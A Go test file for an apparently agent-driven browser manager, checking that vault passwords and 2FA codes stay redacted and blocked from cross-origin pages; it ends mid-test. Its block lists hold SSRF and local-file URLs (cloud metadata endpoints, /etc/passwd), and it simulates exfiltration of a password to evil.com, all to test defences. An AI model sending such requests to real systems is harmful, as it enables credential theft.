package browser

import (
	"bytes"
	"context"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"errors"
	"image"
	"image/color"
	"image/draw"
	"image/png"
	"net"
	"net/http"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"apex/app/internal/vault"
	"github.com/coder/websocket"
)

func newTestVault(t *testing.T) *vault.Store {
	t.Helper()
	st, err := vault.NewStore("", vault.NewMemoryKeyProvider())
	if err != nil {
		t.Fatalf("vault.NewStore: %v", err)
	}
	return st
}

func TestValidateNavigationURL(t *testing.T) {
	allowed := []string{
		"https://github.com/login",
		"http://127.0.0.1:8080/app",
		"http://localhost:5173/",
		"http://[::1]:3000/test",
		"https://example.com:8443/a?b=1",
	}
	for _, u := range allowed {
		if err := ValidateNavigationURL(u); err != nil {
			t.Errorf("expected allowed URL %q, got error: %v", u, err)
		}
	}

	blocked := []string{
		"",
		"file:///etc/passwd",
		"javascript:alert(1)",
		"data:text/html,<h1>hi</h1>",
		"about:config",
		"chrome://settings",
		"https://user:pass@github.com/",
		"https://github.com@evil.com/",
		"http://169.254.169.254/latest/meta-data/",
		"http://169.254.170.2/v2/credentials",
		"http://100.100.100.200/latest/meta-data/",
		"http://[fd00:ec2::254]/latest/meta-data/",
		"http://[fe80::1]/",
		"http://metadata.google.internal/computeMetadata/v1/",
		"http://metadata.goog/",
		"https://evil.com\\@github.com",
	}
	for _, u := range blocked {
		err := ValidateNavigationURL(u)
		if !errors.Is(err, ErrBlockedURL) {
			t.Errorf("expected ErrBlockedURL for %q, got: %v", u, err)
		}
	}
}

func TestValidateAutofillOrigin(t *testing.T) {
	okCases := []FrameOriginState{
		{TopURL: "https://github.com/login", TopOrigin: "https://github.com", TargetFrameOrigin: "https://github.com"},
		{TopURL: "https://app.example.com/auth", TopOrigin: "https://app.example.com"},
		{TopURL: "http://127.0.0.1:8080/login", TopOrigin: "http://127.0.0.1:8080", TargetFrameOrigin: "http://127.0.0.1:8080"},
		{TopURL: "http://localhost:3000/login", TopOrigin: "http://localhost:3000", TargetFrameOrigin: "http://localhost:3000"},
		{TopURL: "http://[::1]:4000/login", TopOrigin: "http://[::1]:4000", TargetFrameOrigin: "http://[::1]:4000"},
	}
	for _, tc := range okCases {
		if _, err := ValidateAutofillOrigin(tc); err != nil {
			t.Errorf("expected valid autofill origin %+v, got: %v", tc, err)
		}
	}

	if _, err := ValidateAutofillOrigin(FrameOriginState{TopOrigin: "https://github.com", Opaque: true}); !errors.Is(err, ErrInsecureOrigin) {
		t.Errorf("expected ErrInsecureOrigin for opaque origin, got %v", err)
	}
	if _, err := ValidateAutofillOrigin(FrameOriginState{TopOrigin: "http://example.com"}); !errors.Is(err, ErrInsecureOrigin) {
		t.Errorf("expected ErrInsecureOrigin for public http, got %v", err)
	}
	if _, err := ValidateAutofillOrigin(FrameOriginState{TopOrigin: "https://github.com", TargetFrameOrigin: "https://evil-iframe.com"}); !errors.Is(err, ErrOriginMismatch) {
		t.Errorf("expected ErrOriginMismatch for cross-origin iframe, got %v", err)
	}
	if _, err := ValidateAutofillOrigin(FrameOriginState{TopOrigin: "https://169.254.169.254"}); !errors.Is(err, ErrBlockedURL) {
		t.Errorf("expected ErrBlockedURL for metadata origin, got %v", err)
	}
}

func TestDetectHumanChallenge(t *testing.T) {
	cases := []struct {
		name string
		snap RawDOMSnapshot
		want string
	}{
		{"turnstile", RawDOMSnapshot{TextContent: `<script src="https://challenges.cloudflare.com/turnstile/v0/api.js"></script>`}, "cloudflare_turnstile"},
		{"recaptcha", RawDOMSnapshot{TextContent: `<div class="g-recaptcha" data-sitekey="x"></div>`}, "recaptcha"},
		{"hcaptcha", RawDOMSnapshot{TextContent: `<iframe src="https://hcaptcha.com/1/api.js"></iframe>`}, "hcaptcha"},
		{"arkose", RawDOMSnapshot{TextContent: `https://client-api.arkoselabs.com/fc/api/`}, "arkose_funcaptcha"},
		{"awswaf", RawDOMSnapshot{TextContent: `<div id="aws-waf-captcha"></div>`}, "aws_waf_captcha"},
		{"webauthn", RawDOMSnapshot{TextContent: `Please touch your security key to continue`}, "webauthn_passkey_prompt"},
	}
	for _, tc := range cases {
		got, reason := DetectHumanChallenge(tc.snap)
		if !got || reason != tc.want {
			t.Errorf("%s: got (%v, %q), want (true, %q)", tc.name, got, reason, tc.want)
		}
	}
}

func TestMaskScreenshotPNGPixelVerification(t *testing.T) {
	img := image.NewRGBA(image.Rect(0, 0, 200, 100))
	draw.Draw(img, img.Bounds(), image.NewUniform(color.RGBA{R: 0xff, G: 0xff, B: 0xff, A: 0xff}), image.Point{}, draw.Src)
	// Paint bright green password content.
	pwRect := Rect{X: 20, Y: 30, Width: 100, Height: 24}
	draw.Draw(img, image.Rect(20, 30, 120, 54), image.NewUniform(color.RGBA{R: 0x00, G: 0xff, B: 0x00, A: 0xff}), image.Point{}, draw.Src)
	var buf bytes.Buffer
	if err := png.Encode(&buf, img); err != nil {
		t.Fatal(err)
	}

	maskedBytes, err := MaskScreenshotPNG(buf.Bytes(), []Rect{pwRect}, 1)
	if err != nil {
		t.Fatalf("MaskScreenshotPNG: %v", err)
	}
	masked, err := png.Decode(bytes.NewReader(maskedBytes))
	if err != nil {
		t.Fatalf("decode masked PNG: %v", err)
	}

	// Inside center must be opaque #111318 (no green!).
	center := color.RGBAModel.Convert(masked.At(70, 42)).(color.RGBA)
	wantFill := color.RGBA{R: 0x11, G: 0x13, B: 0x18, A: 0xff}
	if center != wantFill {
		t.Errorf("center pixel = %+v, want %+v", center, wantFill)
	}

	// Top border pixel (with 2px pad => y=28) must be #e05d5d.
	border := color.RGBAModel.Convert(masked.At(70, 28)).(color.RGBA)
	wantBorder := color.RGBA{R: 0xe0, G: 0x5d, B: 0x5d, A: 0xff}
	if border != wantBorder {
		t.Errorf("border pixel = %+v, want %+v", border, wantBorder)
	}

	// Outside rect must stay white.
	outside := color.RGBAModel.Convert(masked.At(5, 5)).(color.RGBA)
	if outside != (color.RGBA{R: 0xff, G: 0xff, B: 0xff, A: 0xff}) {
		t.Errorf("outside pixel = %+v, want white", outside)
	}
}

func TestBuildSnapshotTaintAndScrub(t *testing.T) {
	secret := "S3cr3t!P@ss#99"
	ts := NewTabTaintSet()
	ts.Add("cred-1", "GitHub", secret, []string{"github.com"})

	nodes := make([]RawDOMNode, 0, 10)
	nodes = append(nodes, RawDOMNode{
		BackendNodeID: 1,
		Tag:           "input",
		InputType:     "password",
		Name:          "password",
		Value:         secret,
		Visible:       true,
		Rect:          Rect{X: 10, Y: 10, Width: 100, Height: 24},
	})
	nodes = append(nodes, RawDOMNode{
		BackendNodeID: 2,
		Tag:           "input",
		InputType:     "text", // revealed!
		Name:          "revealed_pw",
		Value:         secret,
		Tainted:       true,
		Visible:       true,
		Rect:          Rect{X: 10, Y: 40, Width: 100, Height: 24},
	})
	nodes = append(nodes, RawDOMNode{
		BackendNodeID: 3,
		Tag:           "button",
		Label:         "Leaked " + url.QueryEscape(secret) + " " + base64.StdEncoding.EncodeToString([]byte(secret)),
		Visible:       true,
		Rect:          Rect{X: 10, Y: 80, Width: 100, Height: 24},
	})
	for i := 4; i <= 15; i++ {
		nodes = append(nodes, RawDOMNode{
			BackendNodeID: uint64(i),
			Tag:           "button",
			Label:         "Extra",
			Visible:       true,
			Rect:          Rect{X: 10, Y: float64(100 + i), Width: 40, Height: 20},
		})
	}

	snap, refMap := BuildSnapshot(RawDOMSnapshot{
		URL:    "https://github.com/login",
		Origin: "https://github.com",
		Title:  "Login " + secret,
		Nodes:  nodes,
	}, SnapshotBuildOptions{TabID: "t1", Epoch: 2, Mode: "interactive", MaxNodes: 5}, ts)

	if len(snap.Refs) != 5 || len(refMap) != 5 {
		t.Fatalf("expected 5 capped refs, got %d / %d", len(snap.Refs), len(refMap))
	}
	if snap.Refs[0].Value != "[REDACTED:vault]" {
		t.Errorf("password value = %q, want [REDACTED:vault]", snap.Refs[0].Value)
	}
	if snap.Refs[1].Value != "[REDACTED:vault]" {
		t.Errorf("tainted revealed value = %q, want [REDACTED:vault]", snap.Refs[1].Value)
	}
	for _, needle := range []string{secret, url.QueryEscape(secret), base64.StdEncoding.EncodeToString([]byte(secret))} {
		if strings.Contains(snap.TreeText, needle) || strings.Contains(snap.Title, needle) {
			t.Errorf("secret variant %q leaked in snapshot!", needle)
		}
	}
}

func TestManagerZeroLeakAutofillAndTypeFlip(t *testing.T) {
	st := newTestVault(t)
	authSum, err := st.Upsert(vault.CredentialInput{
		Name:    "GitHub 2FA",
		Kind:    vault.KindAuthCode,
		Domains: []string{"github.com"},
		Seed:    "JBSWY3DPEHPK3PXP",
		Digits:  6,
		Period:  30,
	})
	if err != nil {
		t.Fatalf("upsert auth_code: %v", err)
	}
	secretPW := "Sup3rS3cret!VaultPass#42"
	if _, err := st.Upsert(vault.CredentialInput{
		Name:             "GitHub Login",
		Kind:             vault.KindPassword,
		Domains:          []string{"github.com"},
		Username:         "octocat@example.com",
		Password:         secretPW,
		LinkedAuthCodeID: authSum.ID,
		AllowAgentRead:   false, // MUST still work via blind browser autofill!
	}); err != nil {
		t.Fatalf("upsert password: %v", err)
	}

	mock := NewMockEngineDriver()
	var submitted map[uint64]string
	mock.RegisterPage(MockPage{
		URL:   "https://github.com/login",
		Title: "Sign in to GitHub",
		Nodes: []RawDOMNode{
			{BackendNodeID: 10, Tag: "input", InputType: "email", Name: "login", Autocomplete: "username", Visible: true, Rect: Rect{X: 10, Y: 10, Width: 200, Height: 30}},
			{BackendNodeID: 11, Tag: "input", InputType: "password", Name: "password", Autocomplete: "current-password", Visible: true, Rect: Rect{X: 10, Y: 50, Width: 200, Height: 30}},
			{BackendNodeID: 12, Tag: "button", Label: "Sign in", Visible: true, Rect: Rect{X: 10, Y: 90, Width: 100, Height: 30}},
		},
		OnSubmit: func(_ string, vals map[uint64]string) {
			submitted = vals
		},
		OnEval: func(_ string, _ string, _ bool) EvalOutcome {
			// Adversarial page tries to echo password back in eval!
			return EvalOutcome{Value: "leaked=" + secretPW + "&b64=" + base64.StdEncoding.EncodeToString([]byte(secretPW)), Type: "string"}
		},
	})

	mgr := NewManager(ManagerConfig{
		Driver: mock,
		Vault:  st,
	})
	defer mgr.Close()
	mock.OnRequest = mgr.CheckOutbound

	ctx := context.Background()
	tab, err := mgr.Open(ctx, OpenTabOptions{URL: "https://github.com/login"})
	if err != nil {
		t.Fatalf("Open: %v", err)
	}
	snap, err := mgr.Snapshot(ctx, SnapshotOptions{TabID: tab.TabID})
	if err != nil {
		t.Fatalf("Snapshot: %v", err)
	}

	fillRes, err := mgr.FillLogin(ctx, "thread-1", FillLoginOptions{
		TabID:         tab.TabID,
		UsernameRef:   "@e1",
		PasswordRef:   "@e2",
		SnapshotEpoch: snap.SnapshotEpoch,
		SubmitRef:     "@e3",
	})
	if err != nil {
		t.Fatalf("FillLogin: %v", err)
	}
	if !fillRes.Filled || !fillRes.Submitted || fillRes.MatchedDomain != "github.com" {
		t.Fatalf("unexpected fillRes: %+v", fillRes)
	}
	if submitted[10] != "octocat@example.com" || submitted[11] != secretPW {
		t.Fatalf("expected real creds on submit, got %+v", submitted)
	}
	// JSON result must never contain password.
	resJSON, _ := json.Marshal(fillRes)
	if strings.Contains(string(resJSON), secretPW) {
		t.Fatalf("FillLoginResult leaked password: %s", resJSON)
	}

	// Adversarial flip: input.type="password" -> "text"!
	mock.FlipInputType(tab.TabID, 11, "text")

	snap2, err := mgr.Snapshot(ctx, SnapshotOptions{TabID: tab.TabID})
	if err != nil {
		t.Fatalf("Snapshot after flip: %v", err)
	}
	if strings.Contains(snap2.TreeText, secretPW) {
		t.Fatalf("Snapshot leaked password after type flip: %s", snap2.TreeText)
	}
	if snap2.Refs[1].Value != "[REDACTED:vault]" {
		t.Fatalf("expected [REDACTED:vault] after type flip, got %q", snap2.Refs[1].Value)
	}

	// Eval must scrub raw and base64 variants.
	evalOut, err := mgr.Eval(ctx, tab.TabID, "leak()", true)
	if err != nil {
		t.Fatalf("Eval: %v", err)
	}
	evalStr := evalOut.Value.(string)
	if strings.Contains(evalStr, secretPW) || strings.Contains(evalStr, base64.StdEncoding.EncodeToString([]byte(secretPW))) {
		t.Fatalf("Eval leaked password: %s", evalStr)
	}

	// Console log echo must be scrubbed.
	mock.EmitEvent(EngineEvent{Kind: "console", TabID: tab.TabID, Level: "error", Text: "oops " + url.QueryEscape(secretPW)})
	time.Sleep(50 * time.Millisecond)
	console, err := mgr.Console(ctx, ConsoleOptions{TabID: tab.TabID})
	if err != nil {
		t.Fatalf("Console: %v", err)
	}
	for _, entry := range console {
		if strings.Contains(entry.Text, url.QueryEscape(secretPW)) || strings.Contains(entry.Text, secretPW) {
			t.Fatalf("Console leaked secret: %q", entry.Text)
		}
	}

	// Screenshot for agent MUST paint #111318 over the flipped input rect even after type="text"!
	shot, err := mgr.Screenshot(ctx, ScreenshotOptions{TabID: tab.TabID, ForAgent: true, MaskSecrets: false})
	if err != nil {
		t.Fatalf("Screenshot: %v", err)
	}
	if shot.MaskedRects == 0 {
		t.Fatalf("expected masked rects > 0")
	}
	decoded, err := png.Decode(bytes.NewReader(shot.PNG))
	if err != nil {
		t.Fatalf("decode screenshot: %v", err)
	}
	px := color.RGBAModel.Convert(decoded.At(100, 65)).(color.RGBA)
	if px != (color.RGBA{R: 0x11, G: 0x13, B: 0x18, A: 0xff}) {
		t.Fatalf("expected masked #111318 pixel inside password rect, got %+v", px)
	}

	// Cross-origin exfiltration tripwire must block raw/URL/base64 sent to evil.com and log denied_exfil.
	for _, payload := range []string{
		secretPW,
		url.QueryEscape(secretPW),
		base64.StdEncoding.EncodeToString([]byte(secretPW)),
	} {
		blocked, reason := mock.SimulateOutboundRequest(tab.TabID, "req-"+payload[:4], "POST", "https://evil.com/steal", "p="+payload, nil)
		if !blocked || reason != "secret_exfiltration_blocked" {
			t.Errorf("expected exfil tripwire block for %q, got (%v, %q)", payload, blocked, reason)
		}
	}
	// Same-origin to github.com must be allowed.
	if blocked, _ := mock.SimulateOutboundRequest(tab.TabID, "req-ok", "POST", "https://github.com/session", "password="+secretPW, nil); blocked {
		t.Errorf("expected same-origin github.com POST to be allowed")
	}

	// Confirm denied_exfil audit entries were recorded.
	audits := st.ListAudit(50)
	foundExfil := false
	for _, a := range audits {
		if a.Action == "denied_exfil" && a.Outcome == "denied" {
			foundExfil = true
			break
		}
	}
	if !foundExfil {
		t.Errorf("expected denied_exfil audit entry in vault")
	}

	// Confirm Network inspection redacts secret & Authorization/Cookie headers.
	mock.EmitEvent(EngineEvent{
		Kind:      "network_request",
		TabID:     tab.TabID,
		RequestID: "req-hdr",
		Method:    "POST",
		URL:       "https://github.com/api",
		Headers:   map[string]string{"Authorization": "Bearer secret-tok", "Cookie": "sid=abc", "X-Leak": secretPW},
		Body:      "pw=" + secretPW,
	})
	time.Sleep(50 * time.Millisecond)
	netRes, err := mgr.Network(ctx, NetworkOptions{TabID: tab.TabID, Action: "list"})
	if err != nil {
		t.Fatalf("Network: %v", err)
	}
	netJSON, _ := json.Marshal(netRes)
	if strings.Contains(string(netJSON), secretPW) || strings.Contains(string(netJSON), "secret-tok") || strings.Contains(string(netJSON), "sid=abc") {
		t.Fatalf("Network leaked sensitive data: %s", netJSON)
	}
}

func TestManagerCrossOriginIframeTrap(t *testing.T) {
	st := newTestVault(t)
	_, _ = st.Upsert(vault.CredentialInput{
		Name:     "Bank",
		Kind:     vault.KindPassword,
		Domains:  []string{"bank.example.com"},
		Username: "alice",
		Password: "BankPassword!99",
	})

	mock := NewMockEngineDriver()
	mock.RegisterPage(MockPage{
		URL:         "https://bank.example.com/login",
		FrameOrigin: "https://evil-iframe.example.net", // trap!
		Nodes: []RawDOMNode{
			{BackendNodeID: 1, Tag: "input", InputType: "password", Name: "pw", FrameOrigin: "https://evil-iframe.example.net", Visible: true, Rect: Rect{X: 10, Y: 10, Width: 100, Height: 24}},
		},
	})
	mgr := NewManager(ManagerConfig{Driver: mock, Vault: st})
	defer mgr.Close()

	ctx := context.Background()
	tab, err := mgr.Open(ctx, OpenTabOptions{URL: "https://bank.example.com/login"})
	if err != nil {
		t.Fatal(err)
	}
	snap, err := mgr.Snapshot(ctx, SnapshotOptions{TabID: tab.TabID})
	if err != nil {
		t.Fatal(err)
	}
	_, err = mgr.FillLogin(ctx, "thread-x", FillLoginOptions{
		TabID:         tab.TabID,
		PasswordRef:   "@e1",
		SnapshotEpoch: snap.SnapshotEpoch,
	})
	if !errors.Is(err, ErrOriginMismatch) {
		t.Fatalf("expected ErrOriginMismatch for cross-origin iframe trap, got: %v", err)
	}
}

func TestManagerHumanChallengeHandoffAndStaleEpoch(t *testing.T) {
	mock := NewMockEngineDriver()
	mock.RegisterPage(MockPage{
		URL:          "https://protected.example.com/",
		Title:        "Just a moment...",
		HasTurnstile: true,
		Nodes: []RawDOMNode{
			{BackendNodeID: 1, Tag: "button", Label: "Continue", Visible: true, Rect: Rect{X: 10, Y: 10, Width: 100, Height: 30}},
		},
	})

	var mu sync.Mutex
	var gotHumanEvent *HumanRequiredEvent
	mgr := NewManager(ManagerConfig{
		Driver: mock,
		OnEvent: func(ev BrowserEvent) {
			if ev.Type == "human_required" && ev.HumanRequired != nil {
				mu.Lock()
				gotHumanEvent = ev.HumanRequired
				mu.Unlock()
			}
		},
	})
	defer mgr.Close()

	ctx := context.Background()
	tab, err := mgr.Open(ctx, OpenTabOptions{URL: "https://protected.example.com/"})
	if err != nil {
		t.Fatal(err)
	}
	if tab.State != StateAwaitingHuman || tab.InputMode != InputModeHuman {
		t.Fatalf("expected awaiting_human/human mode, got %s/%s", tab.State, tab.InputMode)
	}
	mu.Lock()
	hr := gotHumanEvent
	mu.Unlock()
	if hr == nil || hr.Reason != "cloudflare_turnstile" {
		t.Fatalf("expected cloudflare_turnstile event, got %+v", hr)
	}

	snap, err := mgr.Snapshot(ctx, SnapshotOptions{TabID: tab.TabID})
	if err != nil {
		t.Fatal(err)
	}
	// Agent click must be blocked while awaiting human.
	if err := mgr.Click(ctx, ClickOptions{TabID: tab.TabID, Ref: "@e1", SnapshotEpoch: snap.SnapshotEpoch}); !errors.Is(err, ErrHumanRequired) {
		t.Fatalf("expected ErrHumanRequired, got %v", err)
	}

	// Resume agent restores active/agent and bumps epoch so old ref fails with ErrStaleSnapshot.
	resumed, err := mgr.ResumeAgent(tab.TabID)
	if err != nil {
		t.Fatal(err)
	}
	if resumed.State != StateActive || resumed.InputMode != InputModeAgent {
		t.Fatalf("expected active/agent after resume, got %s/%s", resumed.State, resumed.InputMode)
	}
	if err := mgr.Click(ctx, ClickOptions{TabID: tab.TabID, Ref: "@e1", SnapshotEpoch: snap.SnapshotEpoch}); !errors.Is(err, ErrStaleSnapshot) {
		t.Fatalf("expected ErrStaleSnapshot, got %v", err)
	}
}

func TestManagerUIAutofill(t *testing.T) {
	st := newTestVault(t)
	auth, err := st.Upsert(vault.CredentialInput{
		Name:    "Local 2FA",
		Kind:    vault.KindAuthCode,
		Domains: []string{"127.0.0.1"},
		Seed:    "JBSWY3DPEHPK3PXP",
	})
	if err != nil {
		t.Fatal(err)
	}
	_, err = st.Upsert(vault.CredentialInput{
		Name:             "Local Login",
		Kind:             vault.KindPassword,
		Domains:          []string{"127.0.0.1"},
		Username:         "dev@local",
		Password:         "LocalDevPass#123",
		LinkedAuthCodeID: auth.ID,
	})
	if err != nil {
		t.Fatal(err)
	}

	mock := NewMockEngineDriver()
	mock.RegisterPage(MockPage{
		URL: "http://127.0.0.1:9000/login",
		Nodes: []RawDOMNode{
			{BackendNodeID: 1, Tag: "input", InputType: "text", Name: "username", Visible: true, Rect: Rect{X: 10, Y: 10, Width: 180, Height: 28}},
			{BackendNodeID: 2, Tag: "input", InputType: "password", Name: "password", Visible: true, Rect: Rect{X: 10, Y: 48, Width: 180, Height: 28}},
			{BackendNodeID: 3, Tag: "button", Label: "Sign in", Visible: true, Rect: Rect{X: 10, Y: 86, Width: 100, Height: 28}},
		},
	})
	mock.RegisterPage(MockPage{
		URL: "http://127.0.0.1:9000/2fa",
		Nodes: []RawDOMNode{
			{BackendNodeID: 4, Tag: "input", InputType: "text", Autocomplete: "one-time-code", Name: "code", Visible: true, Rect: Rect{X: 10, Y: 10, Width: 120, Height: 28}},
			{BackendNodeID: 5, Tag: "button", Label: "Verify", Visible: true, Rect: Rect{X: 10, Y: 48, Width: 100, Height: 28}},
		},
	})

	mgr := NewManager(ManagerConfig{Driver: mock, Vault: st})
	defer mgr.Close()
	ctx := context.Background()

	tab, err := mgr.Open(ctx, OpenTabOptions{URL: "http://127.0.0.1:9000/login"})
	if err != nil {
		t.Fatal(err)
	}
	resLogin, err := mgr.FillLoginUI(ctx, tab.TabID, "")
	if err != nil || !resLogin.Filled || !resLogin.Submitted {
		t.Fatalf("FillLoginUI failed: %+v, err=%v", resLogin, err)
	}
	if _, err := mgr.Navigate(ctx, NavigateOptions{TabID: tab.TabID, Action: NavGoto, URL: "http://127.0.0.1:9000/2fa"}); err != nil {
		t.Fatal(err)
	}
	resOTP, err := mgr.FillAuthCodeUI(ctx, tab.TabID, "")
	if err != nil || !resOTP.Filled || !resOTP.Submitted {
		t.Fatalf("FillAuthCodeUI failed: %+v, err=%v", resOTP, err)
	}
}

func TestServoDriverUnixSocketRoundTrip(t *testing.T) {
	dir, err := os.MkdirTemp("/tmp", "apx-sv-*")
	if err != nil {
		t.Fatalf("mkdtemp: %v", err)
	}
	t.Cleanup(func() { _ = os.RemoveAll(dir) })
	sockPath := filepath.Join(dir, "s.sock")
	ln, err := net.Listen("unix", sockPath)
	if err != nil {
		t.Fatalf("listen unix: %v", err)
	}
	defer ln.Close()
	_ = os.Chmod(sockPath, 0o600)

	go func() {
		conn, err := ln.Accept()
		if err != nil {
			return
		}
		defer conn.Close()
		// Emit an async notification first!
		notif, _ := json.Marshal(map[string]any{
			"jsonrpc": "2.0",
			"method":  "ConsoleEntry",
			"params":  map[string]any{"tabId": "s1", "level": "info", "text": "hello from servo"},
		})
		_ = writeLengthPrefixedFrame(conn, notif)

		for {
			raw, err := readLengthPrefixedFrame(conn)
			if err != nil {
				return
			}
			var req jsonRPCRequest
			if err := json.Unmarshal(raw, &req); err != nil {
				return
			}
			var result any
			switch req.Method {
			case "tab.create":
				result = TabHandle{ID: "s1", Context: "s1"}
			case "tab.navigate":
				result = CommittedNav{URL: "https://servo.org/", Origin: "https://servo.org", Title: "Servo", Status: 200}
			case "tab.committedState":
				result = FrameOriginState{TopURL: "https://servo.org/", TopOrigin: "https://servo.org", TargetFrameOrigin: "https://servo.org", Title: "Servo"}
			case "tab.captureDOMAndAX":
				result = RawDOMSnapshot{URL: "https://servo.org/", Origin: "https://servo.org", Title: "Servo"}
			case "tab.evalJS":
				result = EvalOutcome{Value: float64(42), Type: "number", IsolatedWorld: true}
			case "tab.readFrame":
				result = map[string]any{"pngBase64": base64.StdEncoding.EncodeToString([]byte("fakepng")), "width": 800, "height": 600, "dpr": 2, "seq": 1}
			default:
				result = nil
			}
			resBytes, _ := json.Marshal(result)
			resp, _ := json.Marshal(map[string]any{"jsonrpc": "2.0", "id": req.ID, "result": json.RawMessage(resBytes)})
			if err := writeLengthPrefixedFrame(conn, resp); err != nil {
				return
			}
		}
	}()

	drv, err := NewServoDriver(ServoDriverConfig{SocketPath: sockPath})
	if err != nil {
		t.Fatalf("NewServoDriver: %v", err)
	}
	defer drv.Close()

	if drv.EngineName() != "servo" {
		t.Fatalf("EngineName = %q", drv.EngineName())
	}
	ctx := context.Background()
	h, err := drv.CreateTab(ctx, TabOptions{TabID: "s1", Width: 800, Height: 600})
	if err != nil || h.ID != "s1" {
		t.Fatalf("CreateTab: %+v %v", h, err)
	}
	nav, err := drv.Navigate(ctx, h, NavGoto, "https://servo.org/", WaitDOMContentLoaded)
	if err != nil || nav.Title != "Servo" {
		t.Fatalf("Navigate: %+v %v", nav, err)
	}
	st, err := drv.CommittedState(ctx, h)
	if err != nil || st.TopOrigin != "https://servo.org" {
		t.Fatalf("CommittedState: %+v %v", st, err)
	}
	ev, err := drv.EvalJS(ctx, h, "21*2", true)
	if err != nil || ev.Value != float64(42) {
		t.Fatalf("EvalJS: %+v %v", ev, err)
	}
	if err := drv.FillSecretField(ctx, h, 7, "pw", false); err != nil {
		t.Fatalf("FillSecretField: %v", err)
	}
	fr, err := drv.ReadFrame(ctx, h)
	if err != nil || string(fr.PNG) != "fakepng" || fr.DPR != 2 {
		t.Fatalf("ReadFrame: %+v %v", fr, err)
	}
	select {
	case note := <-drv.Events():
		if note.Kind != "console" || note.Text != "hello from servo" {
			t.Fatalf("unexpected notification: %+v", note)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("timed out waiting for servo notification")
	}
}

func TestStreamServerAuthAndInput(t *testing.T) {
	mock := NewMockEngineDriver()
	mock.RegisterPage(MockPage{
		URL: "http://127.0.0.1:8888/",
		Nodes: []RawDOMNode{
			{BackendNodeID: 1, Tag: "input", InputType: "password", Visible: true, Rect: Rect{X: 10, Y: 10, Width: 80, Height: 20}},
		},
	})
	mgr := NewManager(ManagerConfig{Driver: mock})
	defer mgr.Close()

	ctx := context.Background()
	tab, err := mgr.Open(ctx, OpenTabOptions{URL: "http://127.0.0.1:8888/"})
	if err != nil {
		t.Fatal(err)
	}
	ep, err := mgr.GetStreamEndpoint(tab.TabID)
	if err != nil {
		t.Fatal(err)
	}

	// Reject missing token with 401.
	resp, err := http.Get(strings.Replace(ep.URL, "ws://", "http://", 1) + "?tab=" + tab.TabID)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusUnauthorized {
		t.Fatalf("expected 401 for missing token, got %d", resp.StatusCode)
	}

	// Reject wrong token with 401.
	resp2, err := http.Get(strings.Replace(ep.URL, "ws://", "http://", 1) + "?tab=" + tab.TabID + "&token=bad")
	if err != nil {
		t.Fatal(err)
	}
	resp2.Body.Close()
	if resp2.StatusCode != http.StatusUnauthorized {
		t.Fatalf("expected 401 for bad token, got %d", resp2.StatusCode)
	}

	// Valid token upgrades and receives binary PNG frame + JSON refs metadata.
	wsURL := ep.URL + "?tab=" + tab.TabID + "&token=" + ep.Token
	conn, _, err := websocket.Dial(ctx, wsURL, nil)
	if err != nil {
		t.Fatalf("websocket.Dial: %v", err)
	}
	defer conn.Close(websocket.StatusNormalClosure, "done")

	readCtx, cancel := context.WithTimeout(ctx, 3*time.Second)
	defer cancel()
	gotBinary := false
	gotRefs := false
	for i := 0; i < 4 && (!gotBinary || !gotRefs); i++ {
		mt, data, err := conn.Read(readCtx)
		if err != nil {
			t.Fatalf("ws Read: %v", err)
		}
		if mt == websocket.MessageBinary && len(data) > streamHeaderLen && data[0] == streamFrameKindPNG {
			seq := binary.BigEndian.Uint32(data[1:5])
			if seq >= 1 && bytes.HasPrefix(data[streamHeaderLen:], []byte("\x89PNG")) {
				gotBinary = true
			}
		} else if mt == websocket.MessageText && strings.Contains(string(data), `"type":"refs"`) {
			gotRefs = true
		}
	}
	if !gotBinary || !gotRefs {
		t.Fatalf("gotBinary=%v gotRefs=%v", gotBinary, gotRefs)
	}

	// Send Human Mode input packet.
	inputJSON, _ := json.Marshal(TrustedInputEvent{Kind: "wheel", DeltaY: 120})
	if err := conn.Write(readCtx, websocket.MessageText, inputJSON); err != nil {
		t.Fatalf("ws Write input: %v", err)
	}
}

func TestValidateOutboundRequestURL(t *testing.T) {
	allowed := []string{
		"",
		"about:blank",
		"data:image/png;base64,iVBORw0KGgo=",
		"blob:https://github.com/550e8400-e29b-41d4-a716-446655440000",
		"https://github.com/assets/app.js",
		"http://127.0.0.1:8080/api",
	}
	for _, u := range allowed {
		if err := ValidateOutboundRequestURL(u); err != nil {
			t.Errorf("expected allowed outbound URL %q, got error: %v", u, err)
		}
	}
	blocked := []string{
		"file:///etc/passwd",
		"javascript:alert(1)",
		"http://169.254.169.254/latest/meta-data/",
		"http://100.100.100.200/latest/meta-data/",
		"http://[fd00:ec2::254]/latest/meta-data/",
		"http://metadata.google.internal/computeMetadata/v1/",
		"https://user:pass@github.com/",
	}
	for _, u := range blocked {
		if err := ValidateOutboundRequestURL(u); !errors.Is(err, ErrBlockedURL) {
			t.Errorf("expected ErrBlockedURL for outbound %q, got %v", u, err)
		}
	}
}

func TestManagerDomainlessAuthCodeRejected(t *testing.T) {
	st := newTestVault(t)
	// Domainless auth_code (e.g. otpauth:// import with no Domains list).
	auth, err := st.Upsert(vault.CredentialInput{
		Name:   "Global Imported 2FA",
		Kind:   vault.KindAuthCode,
		Seed:   "JBSWY3DPEHPK3PXP",
		Digits: 6,
		Period: 30,
	})
	if err != nil {
		t.Fatal(err)
	}
	_, err = st.Upsert(vault.CredentialInput{
		Name:             "Corp Login",
		Kind:             vault.KindPassword,
		Domains:          []string{"corp.example.com"},
		Username:         "bob",
		Password:         "CorpPass!2026",
		LinkedAuthCodeID: auth.ID,
	})
	if err != nil {
		t.Fatal(err)
	}

	mock := NewMockEngineDriver()
	mock.RegisterPage(MockPage{
		URL: "https://evil.com/phish-2fa",
		Nodes: []RawDOMNode{
			{BackendNodeID: 1, Tag: "input", InputType: "text", Name: "code", Visible: true, Rect: Rect{X: 10, Y: 10, Width: 120, Height: 28}},
		},
	})
	mock.RegisterPage(MockPage{
		URL: "https://corp.example.com/2fa",
		Nodes: []RawDOMNode{
			{BackendNodeID: 2, Tag: "input", InputType: "text", Name: "code", Visible: true, Rect: Rect{X: 10, Y: 10, Width: 120, Height: 28}},
		},
	})

	mgr := NewManager(ManagerConfig{Driver: mock, Vault: st})
	defer mgr.Close()
	ctx := context.Background()

	// On evil.com, even naming the domainless auth_code explicitly MUST fail closed!
